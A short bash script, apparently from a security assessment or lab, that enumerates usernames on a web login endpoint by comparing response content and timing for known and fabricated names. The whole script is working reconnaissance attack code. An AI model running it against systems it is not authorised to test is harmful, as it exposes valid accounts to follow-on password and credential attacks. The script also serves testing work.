#!/usr/bin/env bash
# Username enumeration via response-content and timing differences on the login
# and forgot-password endpoints (both are documented in source as returning
# distinguishable "User not found" vs. valid-user responses).
TARGET=${1:-192.0.2.141}
echo "[AccountEnum-Timing] Probing known vs. unknown usernames..."
for user in alice bob admin nonexistent_probe_$RANDOM another_fake_$RANDOM; do
  t0=$(date +%s.%N)
  resp=$(curl -s --max-time 8 -X POST "http://$TARGET:8083/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$user\",\"password\":\"wrong_password_probe\"}")
  t1=$(date +%s.%N)
  ELAPSED_T0="$t0" ELAPSED_T1="$t1" ENUM_USER="$user" ENUM_RESP="$resp" python3 -c "
import os
t0 = float(os.environ['ELAPSED_T0']); t1 = float(os.environ['ELAPSED_T1'])
print(f\"user={os.environ['ENUM_USER']} elapsed={t1-t0:.4f}s resp={os.environ['ENUM_RESP']}\")
"
done
